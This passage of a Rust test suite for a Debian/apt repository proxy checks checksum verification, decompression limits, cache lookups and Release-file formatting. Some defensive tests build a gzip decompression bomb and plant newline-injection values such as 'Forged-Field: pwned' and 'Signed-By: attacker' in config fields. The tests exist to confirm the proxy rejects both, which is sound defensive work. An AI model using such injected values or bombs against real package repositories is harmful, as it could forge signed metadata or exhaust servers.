            verify_index_against_release(&table, "main/binary-amd64/Packages", content),
            IndexVerification::Mismatch
        );
    }

    #[test]
    fn test_verify_index_against_release_err_on_size_mismatch() {
        let content = b"body";
        let sha = hex::encode(Sha256::digest(content));
        // Correct sha, wrong size.
        let table = release_table("main/binary-amd64/Packages", &sha, 999_999);
        assert_eq!(
            verify_index_against_release(&table, "main/binary-amd64/Packages", content),
            IndexVerification::Mismatch
        );
    }

    #[test]
    fn test_verify_index_against_release_not_covered() {
        let table = release_table("main/binary-amd64/Packages", "abc", 3);
        assert_eq!(
            verify_index_against_release(&table, "main/i18n/Translation-en", b"anything"),
            IndexVerification::NotCovered
        );
    }

    #[test]
    fn test_verify_index_against_release_by_hash() {
        let content = b"by-hash body";
        let sha = hex::encode(Sha256::digest(content));
        let path = format!("main/binary-amd64/by-hash/SHA256/{}", sha);
        let empty = HashMap::new();
        assert_eq!(
            verify_index_against_release(&empty, &path, content),
            IndexVerification::Verified
        );
        // Wrong bytes for the claimed by-hash digest -> mismatch.
        assert_eq!(
            verify_index_against_release(&empty, &path, b"tampered"),
            IndexVerification::Mismatch
        );
    }

    #[test]
    fn test_resolve_pool_deb_checksum_hit_and_miss() {
        let mut map = HashMap::new();
        map.insert(
            "pool/main/n/nginx/nginx_1.24.0-1_amd64.deb".to_string(),
            ("deadbeef".to_string(), 512u64),
        );
        assert_eq!(
            resolve_pool_deb_checksum(&map, "pool/main/n/nginx/nginx_1.24.0-1_amd64.deb"),
            Some("deadbeef".to_string())
        );
        assert_eq!(
            resolve_pool_deb_checksum(&map, "pool/main/c/curl/curl_8.0.1-1_amd64.deb"),
            None
        );
    }

    #[test]
    fn test_is_matching_packages_index() {
        assert!(is_matching_packages_index(
            "dists/bookworm/main/binary-amd64/Packages.gz",
            "main",
            "amd64"
        ));
        assert!(is_matching_packages_index(
            "dists/jammy/main/binary-amd64/Packages",
            "main",
            "amd64"
        ));
        // Wrong component / arch / not a Packages leaf.
        assert!(!is_matching_packages_index(
            "dists/bookworm/contrib/binary-amd64/Packages.gz",
            "main",
            "amd64"
        ));
        assert!(!is_matching_packages_index(
            "dists/bookworm/main/binary-arm64/Packages.gz",
            "main",
            "amd64"
        ));
        assert!(!is_matching_packages_index(
            "dists/bookworm/main/binary-amd64/Release",
            "main",
            "amd64"
        ));
    }

    fn gzip(bytes: &[u8]) -> Vec<u8> {
        let mut enc = GzBuilder::new().write(Vec::new(), Compression::default());
        enc.write_all(bytes).unwrap();
        enc.finish().unwrap()
    }

    fn xz(bytes: &[u8]) -> Vec<u8> {
        let mut enc = xz2::write::XzEncoder::new(Vec::new(), 6);
        enc.write_all(bytes).unwrap();
        enc.finish().unwrap()
    }

    #[test]
    fn test_decompress_packages_index_honest_gz_and_xz() {
        let body = b"Package: hello\nFilename: pool/main/h/hello/hello_1.0_amd64.deb\nSHA256: abc\nSize: 10\n";
        assert_eq!(
            decompress_packages_index("dists/x/main/binary-amd64/Packages.gz", &gzip(body)),
            Some(String::from_utf8(body.to_vec()).unwrap())
        );
        assert_eq!(
            decompress_packages_index("dists/x/main/binary-amd64/Packages.xz", &xz(body)),
            Some(String::from_utf8(body.to_vec()).unwrap())
        );
        // Plain (uncompressed) passes through unchanged.
        assert_eq!(
            decompress_packages_index("dists/x/main/binary-amd64/Packages", body),
            Some(String::from_utf8(body.to_vec()).unwrap())
        );
    }

    /// #5170: Ubuntu's release pockets publish `Packages.xz` as two xz streams,
    /// and the data can be in the second.
    #[test]
    fn test_decompress_packages_index_reads_every_xz_stream() {
        let body = b"Package: hello\nFilename: pool/main/h/hello/hello_1_amd64.deb\n";
        let mut two_streams = xz(b"");
        two_streams.extend(xz(body));
        assert_eq!(
            decompress_packages_index("dists/noble/main/binary-amd64/Packages.xz", &two_streams)
                .as_deref()
                .map(str::as_bytes),
            Some(&body[..])
        );
    }

    #[test]
    fn test_decompress_packages_index_bomb_hits_cap_returns_none() {
        // A highly-compressible payload that expands past the decompressed cap.
        // ~200 MiB of zeros compresses to a few hundred KiB but must NOT be
        // expanded into memory — the cap returns None (unresolvable), no OOM.
        let bomb = vec![0u8; (MAX_DECOMPRESSED_INDEX_BYTES as usize) + (16 * 1024 * 1024)];
        let gz = gzip(&bomb);
        assert!(
            gz.len() <= MAX_COMPRESSED_INDEX_BYTES,
            "test bomb should slip past the compressed-size pre-check to exercise the decode cap"
        );
        assert_eq!(
            decompress_packages_index("dists/x/main/binary-amd64/Packages.gz", &gz),
            None
        );
    }

    #[test]
    fn test_decompress_packages_index_oversized_compressed_skipped() {
        let too_big = vec![7u8; MAX_COMPRESSED_INDEX_BYTES + 1];
        assert_eq!(
            decompress_packages_index("dists/x/main/binary-amd64/Packages.gz", &too_big),
            None
        );
    }

    fn packages_text(deb: &str, sha: &str) -> String {
        format!("Package: p\nFilename: {deb}\nSize: 4\nSHA256: {sha}\n")
    }

    #[tokio::test]
    async fn parsed_packages_index_answers_as_a_direct_parse_for_every_encoding() {
        let deb = "pool/main/e/enc/enc_1_amd64.deb";
        let text = packages_text(deb, &"e".repeat(64));
        let plain = text.clone().into_bytes();
        for (name, bytes) in [
            ("dists/x/main/binary-amd64/Packages", plain.clone()),
            ("dists/x/main/binary-amd64/Packages.gz", gzip(&plain)),
            ("dists/x/main/binary-amd64/Packages.xz", xz(&plain)),
        ] {
            let digest = crate::services::storage_service::StorageService::calculate_hash(&bytes);
            let table = parsed_packages_index(&digest, name, &bytes)
                .await
                .expect("decode slot")
                .expect("decodes");
            assert_eq!(*table, crate::formats::debian::parse_packages_index(&text));
        }
    }

    #[tokio::test]
    async fn parsed_packages_index_decodes_an_oversized_index_only_once() {
        let too_big = vec![9u8; MAX_COMPRESSED_INDEX_BYTES + 1];
        let digest = crate::services::storage_service::StorageService::calculate_hash(&too_big);
        let name = "dists/x/main/binary-amd64/Packages.gz";
        let refused = parsed_packages_index(&digest, name, &too_big)
            .await
            .expect("decode slot");
        let again = parsed_packages_index(&digest, name, &gzip(b"Package: p\n"))
            .await
            .expect("decode slot");
        assert!(refused.is_none() && again.is_none());
    }

    #[tokio::test]
    async fn tier_b_reads_index_paths_from_catalog() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let index_path = "dists/noble/main/binary-amd64/Packages";
        let deb = "pool/main/h/hello/hello_1.0_amd64.deb";
        let sha = "a".repeat(64);
        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(wm_path(format!("/{index_path}")))
            .respond_with(ResponseTemplate::new(200).set_body_string(format!(
                "Package: hello\nFilename: {deb}\nSize: 4\nSHA256: {sha}\n"
            )))
            .mount(&server)
            .await;
        Mock::given(method("GET"))
            .and(wm_path("/dists/noble/InRelease"))
            .respond_with(ResponseTemplate::new(200).set_body_string("release"))
            .mount(&server)
            .await;

        let tmp = std::env::temp_dir().join(format!("dbg-tierb-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let repo_id = insert_remote_debian_member(&pool, root, &server.uri()).await;
        let repo_key: String = sqlx::query_scalar("SELECT key FROM repositories WHERE id = $1")
            .bind(repo_id)
            .fetch_one(&pool)
            .await
            .expect("repo key");
        let repo = proxy_helpers::build_remote_repo_with_format(
            repo_id,
            &repo_key,
            &server.uri(),
            RepositoryFormat::Debian,
        );
        proxy
            .fetch_artifact(&repo, index_path)
            .await
            .expect("cache index");
        proxy
            .fetch_artifact(&repo, "dists/noble/InRelease")
            .await
            .expect("cache release");

        let listed = resolve_pool_expected_checksum(&pool, &proxy, repo_id, &repo_key, "main", deb)
            .await
            .expect("listed");
        let unlisted = resolve_pool_expected_checksum(
            &pool,
            &proxy,
            repo_id,
            &repo_key,
            "main",
            "pool/main/h/hello/hello_2.0_amd64.deb",
        )
        .await
        .expect("unlisted");

        sqlx::query("DELETE FROM proxy_cache_artifacts WHERE repository_id = $1 AND path = $2")
            .bind(repo_id)
            .bind(index_path)
            .execute(&pool)
            .await
            .expect("drop index row");
        let not_in_catalog =
            resolve_pool_expected_checksum(&pool, &proxy, repo_id, &repo_key, "main", deb)
                .await
                .expect("not in catalog");

        sqlx::query("DELETE FROM proxy_cache_artifacts WHERE repository_id = $1")
            .bind(repo_id)
            .execute(&pool)
            .await
            .expect("drop catalog");
        let pre_catalog =
            resolve_pool_expected_checksum(&pool, &proxy, repo_id, &repo_key, "main", deb)
                .await
                .expect("pre-catalog cache");

        let _ = sqlx::query("DELETE FROM repositories WHERE id = $1")
            .bind(repo_id)
            .execute(&pool)
            .await;
        let _ = std::fs::remove_dir_all(&tmp);

        assert_eq!(listed, Some(sha.clone()));
        assert_eq!(unlisted, None);
        assert_eq!(not_in_catalog, None);
        assert_eq!(pre_catalog, Some(sha));
    }

    /// #6650: the lookup runs on every pool download over the same cached
    /// indexes, so it reads their sidecars through the metadata LRU instead of
    /// storage. With the sidecar removed behind the service's back, a second
    /// lookup inside the LRU window still finds the index: it did not go back
    /// to storage for the sidecar.
    #[tokio::test]
    async fn tier_b_reads_index_sidecars_through_the_metadata_lru() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let index_path = "dists/noble/main/binary-amd64/Packages";
        let deb = "pool/main/h/hello/hello_1.0_amd64.deb";
        let sha = "b".repeat(64);
        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(wm_path(format!("/{index_path}")))
            .respond_with(ResponseTemplate::new(200).set_body_string(format!(
                "Package: hello\nFilename: {deb}\nSize: 4\nSHA256: {sha}\n"
            )))
            .mount(&server)
            .await;

        let tmp = std::env::temp_dir().join(format!("dbg-tierb-lru-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let repo_id = insert_remote_debian_member(&pool, root, &server.uri()).await;
        let repo_key: String = sqlx::query_scalar("SELECT key FROM repositories WHERE id = $1")
            .bind(repo_id)
            .fetch_one(&pool)
            .await
            .expect("repo key");
        let repo = proxy_helpers::build_remote_repo_with_format(
            repo_id,
            &repo_key,
            &server.uri(),
            RepositoryFormat::Debian,
        );
        proxy
            .fetch_artifact(&repo, index_path)
            .await
            .expect("cache index");

        let first = resolve_pool_expected_checksum(&pool, &proxy, repo_id, &repo_key, "main", deb)
            .await
            .expect("first lookup");
        let sidecar = crate::services::proxy_service::ProxyService::cache_metadata_key(
            &crate::services::proxy_cache_scope::ProxyCacheScope::unscoped(),
            &repo_key,
            index_path,
        )
        .expect("sidecar key");
        std::fs::remove_file(tmp.join(&sidecar)).expect("remove sidecar");
        let second = resolve_pool_expected_checksum(&pool, &proxy, repo_id, &repo_key, "main", deb)
            .await
            .expect("second lookup");

        let _ = sqlx::query("DELETE FROM repositories WHERE id = $1")
            .bind(repo_id)
            .execute(&pool)
            .await;
        let _ = std::fs::remove_dir_all(&tmp);

        assert_eq!(first, Some(sha.clone()));
        assert_eq!(second, Some(sha), "the second lookup re-read the sidecar");
    }

    /// A Debian remote with `documents` (path, body) fetched into a proxy cache
    /// under a temporary directory.
    async fn cached_debian_remote(
        pool: &sqlx::PgPool,
        documents: &[(&str, String)],
    ) -> (
        std::sync::Arc<ProxyService>,
        MockServer,
        Uuid,
        String,
        std::path::PathBuf,
    ) {
        let server = MockServer::start().await;
        for (path, body) in documents {
            Mock::given(method("GET"))
                .and(wm_path(format!("/{path}")))
                .respond_with(ResponseTemplate::new(200).set_body_string(body.clone()))
                .mount(&server)
                .await;
        }
        let tmp = std::env::temp_dir().join(format!("dbg-parsed-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let repo_id = insert_remote_debian_member(pool, root, &server.uri()).await;
        let repo_key: String = sqlx::query_scalar("SELECT key FROM repositories WHERE id = $1")
            .bind(repo_id)
            .fetch_one(pool)
            .await
            .expect("repo key");
        let repo = proxy_helpers::build_remote_repo_with_format(
            repo_id,
            &repo_key,
            &server.uri(),
            RepositoryFormat::Debian,
        );
        for (path, _) in documents {
            proxy.fetch_artifact(&repo, path).await.expect("cache");
        }
        (proxy, server, repo_id, repo_key, tmp)
    }

    fn cached_body_file(tmp: &std::path::Path, repo_key: &str, path: &str) -> std::path::PathBuf {
        let key = crate::services::proxy_service::ProxyService::cache_storage_key(
            &crate::services::proxy_cache_scope::ProxyCacheScope::unscoped(),
            repo_key,
            path,
        )
        .expect("body key");
        tmp.join(key)
    }

    async fn drop_debian_remote(pool: &sqlx::PgPool, repo_id: Uuid, tmp: &std::path::Path) {
        let _ = sqlx::query("DELETE FROM repositories WHERE id = $1")
            .bind(repo_id)
            .execute(pool)
            .await;
        let _ = std::fs::remove_dir_all(tmp);
    }

    /// #7625: with the index's body gone from storage, the second lookup can
    /// only be answered from the parsed table.
    #[tokio::test]
    async fn tier_b_answers_a_repeat_lookup_without_reading_the_index_7625() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let index = "dists/noble/main/binary-amd64/Packages";
        let deb = "pool/main/r/repeat/repeat_1.0_amd64.deb";
        let sha = "c".repeat(64);
        let (proxy, _server, repo_id, repo_key, tmp) =
            cached_debian_remote(&pool, &[(index, packages_text(deb, &sha))]).await;

        let first = resolve_pool_expected_checksum(&pool, &proxy, repo_id, &repo_key, "main", deb)
            .await
            .expect("first lookup");
        std::fs::remove_file(cached_body_file(&tmp, &repo_key, index)).expect("remove body");
        let second = resolve_pool_expected_checksum(&pool, &proxy, repo_id, &repo_key, "main", deb)
            .await
            .expect("second lookup");
        drop_debian_remote(&pool, repo_id, &tmp).await;

        assert_eq!(first, Some(sha.clone()));
        assert_eq!(second, Some(sha), "the second lookup read the index again");
    }

    /// #7625: the scan gate's lookup, whose index the suite's `Release` names.
    #[tokio::test]
    async fn gate_answers_a_repeat_lookup_without_reading_the_index_7625() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let index = "dists/noble/main/binary-amd64/Packages";
        let deb = "pool/main/g/gated/gated_1.0_amd64.deb";
        let sha = "d".repeat(64);
        let packages = packages_text(deb, &sha);
        let digest =
            crate::services::storage_service::StorageService::calculate_hash(packages.as_bytes());
        let release = format!(
            "Origin: Ubuntu\nSuite: noble\nVersion: 24.04\nCodename: noble\nSHA256:\n {digest} {} main/binary-amd64/Packages\n",
            packages.len()
        );
        let (proxy, server, repo_id, repo_key, tmp) = cached_debian_remote(
            &pool,
            &[(index, packages), ("dists/noble/Release", release)],
        )
        .await;
        let uri = server.uri();
        let lookup = || {
            resolve_gated_pool_index_entry(&pool, &proxy, (repo_id, &repo_key, &uri), "main", deb)
        };

        let first = lookup().await.expect("first lookup");
        std::fs::remove_file(cached_body_file(&tmp, &repo_key, index)).expect("remove body");
        server.reset().await;
        let second = lookup().await.expect("second lookup");
        drop_debian_remote(&pool, repo_id, &tmp).await;

        assert_eq!(first.as_ref().map(|(sha, _)| sha), Some(&sha));
        assert_eq!(second, first, "the second lookup read the index again");
    }

    /// #7625: an expired index decides nothing on the client path, held table
    /// or not, while the scan gate still reads it.
    #[tokio::test]
    async fn cached_digest_honours_expiry_unless_told_to_ignore_it_7625() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let index = "dists/noble/main/binary-amd64/Packages";
        let deb = "pool/main/x/expired/expired_1.0_amd64.deb";
        let packages = packages_text(deb, &"e".repeat(64));
        let digest =
            crate::services::storage_service::StorageService::calculate_hash(packages.as_bytes());
        let (proxy, _server, repo_id, repo_key, tmp) =
            cached_debian_remote(&pool, &[(index, packages)]).await;

        let fresh = proxy.cached_digest(&repo_key, index, false).await;
        let held = resolve_pool_expected_checksum(&pool, &proxy, repo_id, &repo_key, "main", deb)
            .await
            .expect("fresh lookup");
        sqlx::query(
            "INSERT INTO repository_config (repository_id, key, value) \
             VALUES ($1, 'cache_ttl_secs', '1')",
        )
        .bind(repo_id)
        .execute(&pool)
        .await
        .expect("short ttl");
        proxy.invalidate_cache_ttl_override(repo_id).await;
        tokio::time::sleep(std::time::Duration::from_millis(1100)).await;
        let expired = proxy.cached_digest(&repo_key, index, false).await;
        let ignoring = proxy.cached_digest(&repo_key, index, true).await;
        let after = resolve_pool_expected_checksum(&pool, &proxy, repo_id, &repo_key, "main", deb)
            .await
            .expect("expired lookup");
        drop_debian_remote(&pool, repo_id, &tmp).await;

        assert_eq!(fresh.as_deref(), Some(digest.as_str()));
        assert!(held.is_some());
        assert_eq!(expired, None);
        assert_eq!(ignoring.as_deref(), Some(digest.as_str()));
        assert_eq!(after, None, "an expired index answered from its held table");
    }

    #[tokio::test]
    async fn tier_b_finds_security_archive_files_under_pool_updates() {
        // `pool/updates/main/...` (the Debian security archive) is listed by
        // `dists/{suite}/main/binary-*/Packages`. pool_download passes the
        // route's component, `updates`; Tier B must still find the main index,
        // or these files are cached without the checksum gate.
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let index_path = "dists/bookworm-security/main/binary-amd64/Packages";
        let deb = "pool/updates/main/h/hello/hello_1.0_amd64.deb";
        let sha = "b".repeat(64);
        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(wm_path(format!("/{index_path}")))
            .respond_with(ResponseTemplate::new(200).set_body_string(format!(
                "Package: hello\nFilename: {deb}\nSize: 4\nSHA256: {sha}\n"
            )))
            .mount(&server)
            .await;
        Mock::given(method("GET"))
            .and(wm_path("/dists/bookworm-security/InRelease"))
            .respond_with(ResponseTemplate::new(200).set_body_string("release"))
            .mount(&server)
            .await;

        let tmp = std::env::temp_dir().join(format!("dbg-tierb-sec-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).expect("tmp");
        let root = tmp.to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(pool.clone(), root);
        let repo_id = insert_remote_debian_member(&pool, root, &server.uri()).await;
        let repo_key: String = sqlx::query_scalar("SELECT key FROM repositories WHERE id = $1")
            .bind(repo_id)
            .fetch_one(&pool)
            .await
            .expect("repo key");
        let repo = proxy_helpers::build_remote_repo_with_format(
            repo_id,
            &repo_key,
            &server.uri(),
            RepositoryFormat::Debian,
        );
        proxy
            .fetch_artifact(&repo, index_path)
            .await
            .expect("cache index");
        proxy
            .fetch_artifact(&repo, "dists/bookworm-security/InRelease")
            .await
            .expect("cache release");

        let found =
            resolve_pool_expected_checksum(&pool, &proxy, repo_id, &repo_key, "updates", deb)
                .await
                .expect("resolve");

        let _ = sqlx::query("DELETE FROM repositories WHERE id = $1")
            .bind(repo_id)
            .execute(&pool)
            .await;
        let _ = std::fs::remove_dir_all(&tmp);

        assert_eq!(found, Some(sha));
    }
}

// --------------------------------------------------------------------------
// Unit tests: newline normalization & deb822 formatting helpers
// --------------------------------------------------------------------------

#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod apt_release_helpers_tests {
    use super::*;

    // -- contains_newline ---------------------------------------------------

    #[test]
    fn test_contains_newline_no_newline() {
        assert!(!contains_newline("plain text"));
        assert!(!contains_newline(""));
    }

    #[test]
    fn test_contains_newline_lf() {
        assert!(contains_newline("line1\nline2"));
    }

    #[test]
    fn test_contains_newline_crlf() {
        assert!(contains_newline("line1\r\nline2"));
    }

    #[test]
    fn test_contains_newline_cr() {
        assert!(contains_newline("line1\rline2"));
    }

    // -- normalize_newlines -------------------------------------------------

    #[test]
    fn test_normalize_newlines_no_change() {
        assert_eq!(normalize_newlines("plain text"), "plain text");
    }

    #[test]
    fn test_normalize_newlines_lf_unchanged() {
        assert_eq!(normalize_newlines("a\nb"), "a\nb");
    }

    #[test]
    fn test_normalize_newlines_crlf_to_lf() {
        assert_eq!(normalize_newlines("a\r\nb"), "a\nb");
    }

    #[test]
    fn test_normalize_newlines_cr_to_lf() {
        assert_eq!(normalize_newlines("a\rb"), "a\nb");
    }

    #[test]
    fn test_normalize_newlines_mixed() {
        let input = "line1\r\nline2\nline3\rline4";
        let expected = "line1\nline2\nline3\nline4";
        assert_eq!(normalize_newlines(input), expected);
    }

    // -- take_first_line ----------------------------------------------------

    #[test]
    fn test_take_first_line_single() {
        assert_eq!(take_first_line("hello"), "hello");
    }

    #[test]
    fn test_take_first_line_lf() {
        assert_eq!(take_first_line("hello\nworld"), "hello");
    }

    #[test]
    fn test_take_first_line_crlf() {
        assert_eq!(take_first_line("hello\r\nworld"), "hello");
    }

    #[test]
    fn test_take_first_line_cr() {
        assert_eq!(take_first_line("hello\rworld"), "hello");
    }

    #[test]
    fn test_take_first_line_trims() {
        assert_eq!(take_first_line("  hello  \nworld"), "hello");
    }

    // -- format_deb822_description ------------------------------------------

    #[test]
    fn test_format_deb822_single_line() {
        assert_eq!(format_deb822_description("A single line"), "A single line");
    }

    #[test]
    fn test_format_deb822_multi_line_continuation() {
        let input = "First line\nSecond line";
        assert_eq!(format_deb822_description(input), "First line\n Second line");
    }

    #[test]
    fn test_format_deb822_empty_lines_bare_dot() {
        let input = "Header\n\nBody\n\nFooter";
        assert_eq!(
            format_deb822_description(input),
            "Header\n .\n Body\n .\n Footer"
        );
    }

    #[test]
    fn test_format_deb822_trims_continuation_lines() {
        let input = "First\n  indented line  ";
        assert_eq!(format_deb822_description(input), "First\n indented line");
    }

    #[test]
    fn test_format_deb822_crlf_handling() {
        let input = "Header\r\n\r\nBody";
        assert_eq!(format_deb822_description(input), "Header\n .\n Body");
    }

    // -- push_control_field -------------------------------------------------

    #[test]
    fn test_push_control_field_single_line() {
        let mut text = String::new();
        push_control_field(&mut text, "Key", "value");
        assert_eq!(text, "Key: value\n");
    }

    #[test]
    fn test_push_control_field_multi_line() {
        let mut text = String::new();
        push_control_field(&mut text, "Desc", "Line1\nLine2");
        assert_eq!(text, "Desc: Line1\n Line2\n");
    }

    #[test]
    fn test_push_control_field_empty_line_bare_dot() {
        let mut text = String::new();
        push_control_field(&mut text, "Desc", "Line1\n\nLine3");
        assert_eq!(text, "Desc: Line1\n .\n Line3\n");
    }

    #[test]
    fn test_push_control_field_empty_value() {
        let mut text = String::new();
        push_control_field(&mut text, "Key", "");
        assert_eq!(text, "");
    }
}

// --------------------------------------------------------------------------
// DB-backed tests: fetch_apt_release_metadata defaults + injection defense
// (generation-layer, defense-in-depth for #2489)
// --------------------------------------------------------------------------

#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod apt_release_metadata_db_tests {
    use super::*;
    use crate::api::handlers::test_db_helpers as tdh;
    use uuid::Uuid;

    /// Insert a hosted (local) Debian repo and return its id + storage dir.
    async fn insert_hosted_debian(pool: &sqlx::PgPool) -> (Uuid, std::path::PathBuf) {
        let id = Uuid::new_v4();
        let key = format!("apt-meta-{}", id.simple());
        let dir = std::env::temp_dir().join(format!("apt-meta-{id}"));
        std::fs::create_dir_all(&dir).expect("create storage dir");
        sqlx::query(
            "INSERT INTO repositories (id, key, name, storage_path, repo_type, format) \
             VALUES ($1, $2, $3, $4, 'local'::repository_type, 'debian'::repository_format)",
        )
        .bind(id)
        .bind(&key)
        .bind(&key)
        .bind(&*dir.to_string_lossy())
        .execute(pool)
        .await
        .expect("insert hosted debian repo");
        (id, dir)
    }

    async fn set_cfg(pool: &sqlx::PgPool, repo_id: Uuid, key: &str, value: &str) {
        sqlx::query(
            "INSERT INTO repository_config (repository_id, key, value) VALUES ($1, $2, $3)",
        )
        .bind(repo_id)
        .bind(key)
        .bind(value)
        .execute(pool)
        .await
        .expect("insert repository_config");
    }

    async fn cleanup(pool: &sqlx::PgPool, repo_id: Uuid, dir: &std::path::Path) {
        let _ = sqlx::query("DELETE FROM repository_config WHERE repository_id = $1")
            .bind(repo_id)
            .execute(pool)
            .await;
        let _ = sqlx::query("DELETE FROM repositories WHERE id = $1")
            .bind(repo_id)
            .execute(pool)
            .await;
        let _ = std::fs::remove_dir_all(dir);
    }

    /// A repo with no apt_* config must fall back to the "artifact-keeper"
    /// defaults for Origin/Label and omit Version/Description — i.e. the exact
    /// pre-#2489 behavior, so existing hosted Debian repos never regress.
    #[tokio::test]
    async fn test_fetch_apt_release_metadata_defaults() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let (repo_id, dir) = insert_hosted_debian(&pool).await;

        let (origin, label, version, description) = fetch_apt_release_metadata(&pool, repo_id)
            .await
            .expect("read apt release metadata");
        assert_eq!(
            origin, "artifact-keeper",
            "default Origin must be preserved"
        );
        assert_eq!(label, "artifact-keeper", "default Label must be preserved");
        assert_eq!(version, None, "Version omitted when unset");
        assert_eq!(description, None, "Description omitted when unset");

        cleanup(&pool, repo_id, &dir).await;
    }

    /// Configured values are read back verbatim.
    #[tokio::test]
    async fn test_fetch_apt_release_metadata_custom_values() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let (repo_id, dir) = insert_hosted_debian(&pool).await;
        set_cfg(&pool, repo_id, "apt_origin", "Acme Corp").await;
        set_cfg(&pool, repo_id, "apt_label", "Acme Staging").await;
        set_cfg(&pool, repo_id, "apt_release_version", "2026.07").await;
        set_cfg(&pool, repo_id, "apt_description", "Internal mirror").await;

        let (origin, label, version, description) = fetch_apt_release_metadata(&pool, repo_id)
            .await
            .expect("read apt release metadata");
        assert_eq!(origin, "Acme Corp");
        assert_eq!(label, "Acme Staging");
        assert_eq!(version.as_deref(), Some("2026.07"));
        assert_eq!(description.as_deref(), Some("Internal mirror"));

        cleanup(&pool, repo_id, &dir).await;
    }

    /// Defense-in-depth: even if a multi-line value bypasses the API layer and
    /// lands in `repository_config` directly (e.g. via a migration, an admin
    /// SQL edit, or a future code path), the generation layer must NOT emit the
    /// injected trailing content as forged Release fields. `apt_origin`,
    /// `apt_label`, and `apt_release_version` are reduced to their first line;
    /// this is what prevents `Origin:`/`Label:`/`Version:` newline injection
    /// from appending arbitrary lines to the signed Release file.
    #[tokio::test]
    async fn test_fetch_apt_release_metadata_strips_injected_newlines() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let (repo_id, dir) = insert_hosted_debian(&pool).await;
        // Directly plant forged values that the API would have rejected.
        set_cfg(&pool, repo_id, "apt_origin", "evil\nForged-Field: pwned").await;
        set_cfg(&pool, repo_id, "apt_label", "l1\r\nSigned-By: attacker").await;
        set_cfg(
            &pool,
            repo_id,
            "apt_release_version",
            "9.9\rNotAutomatic: no",
        )
        .await;

        let (origin, label, version, _desc) = fetch_apt_release_metadata(&pool, repo_id)
            .await
            .expect("read apt release metadata");
        assert_eq!(origin, "evil", "Origin must be reduced to its first line");
        assert!(!origin.contains('\n') && !origin.contains('\r'));
        assert_eq!(label, "l1", "Label must be reduced to its first line");
        assert!(!label.contains('\n') && !label.contains('\r'));
        assert_eq!(
            version.as_deref(),
            Some("9.9"),
            "Version must be reduced to its first line"
        );

        // Prove it end-to-end at the Release string level: a forged field name
        // must never appear at column 0 (which is how apt parses a new field).
        let origin_line = format!("Origin: {origin}\n");
        assert!(!origin_line.contains("\nForged-Field:"));

        cleanup(&pool, repo_id, &dir).await;
    }

    /// A multi-line `apt_description` is preserved (it is deb822-formatted at
    /// render time) but must not be usable to inject a bare field: every
    /// continuation line is space-prefixed by `format_deb822_description`.
    #[tokio::test]
    async fn test_apt_description_multiline_cannot_forge_field() {
        let Some(pool) = tdh::try_pool().await else {
            return;
        };
        let (repo_id, dir) = insert_hosted_debian(&pool).await;
        set_cfg(
            &pool,
            repo_id,
            "apt_description",
            "Summary line\nForged-Field: pwned",
        )
        .await;

        let (_o, _l, _v, description) = fetch_apt_release_metadata(&pool, repo_id)
            .await
            .expect("read apt release metadata");
        let desc = description.expect("description present");
        let rendered = format!("Description: {}\n", format_deb822_description(&desc));
        // The second line must be a space-prefixed continuation, never a field.
        assert!(
            rendered.contains("\n Forged-Field: pwned"),
            "continuation line must be space-prefixed: {rendered:?}"
        );
        assert!(
            !rendered.contains("\nForged-Field:"),
            "must not emit a bare (column-0) forged field: {rendered:?}"
        );

        cleanup(&pool, repo_id, &dir).await;
    }

    // -----------------------------------------------------------------------
    // Release document determinism.
    //
    // `Release` and `Release.gpg` are rendered by two independent requests, so
    // the detached signature only verifies if the two renders are byte-
    // identical. These pin that invariant: the render must depend on
    // repository state ONLY, never on when the request arrived.
    // -----------------------------------------------------------------------

    fn render_input_fixture(
        published_at: chrono::DateTime<chrono::Utc>,
        files: &[(String, Vec<u8>)],
    ) -> ReleaseRenderInput<'_> {
        ReleaseRenderInput {
            origin: "artifact-keeper",
            label: "artifact-keeper",
            distribution: "stable",
            version: None,
            description: None,
            published_at,
            architectures: "amd64",
            components: "main",
            files,
        }
    }

    /// The `Date:` field must come from the supplied publish timestamp, not
    /// from the clock. Rendering with a timestamp far in the past must emit
    /// that past date — a `now()` read would emit today instead.
    #[test]
    fn release_date_comes_from_publish_timestamp_not_the_wall_clock() {
        let published_at = chrono::DateTime::<chrono::Utc>::UNIX_EPOCH + chrono::Duration::days(1);
        let doc = render_release_document(&render_input_fixture(published_at, &[]));

        assert!(
            doc.contains("Date: Fri, 02 Jan 1970 00:00:00 UTC\n"),
            "Date: must render the publish timestamp verbatim, got:\n{doc}"
        );
        let this_year = chrono::Utc::now().format("%Y").to_string();
        assert!(
            !doc.contains(&format!("Date: {this_year}"))
                && !doc.contains(&format!(" {this_year} ")),
            "Date: must not be stamped from the wall clock, got:\n{doc}"
        );
    }

    /// Pin the exact `Date:` wire format apt parses (RFC-1123-ish, UTC).
    #[test]
    fn format_release_date_matches_the_apt_wire_format() {
        let t = chrono::DateTime::parse_from_rfc3339("2026-07-17T01:24:11Z")
            .expect("parse fixture")
            .with_timezone(&chrono::Utc);
        assert_eq!(format_release_date(t), "Fri, 17 Jul 2026 01:24:11 UTC");
    }

    /// Same repository state must render identically regardless of how many
    /// times (or in which order) it is rendered — the property that lets the
    /// content-addressed signature cache hand back a signature that still
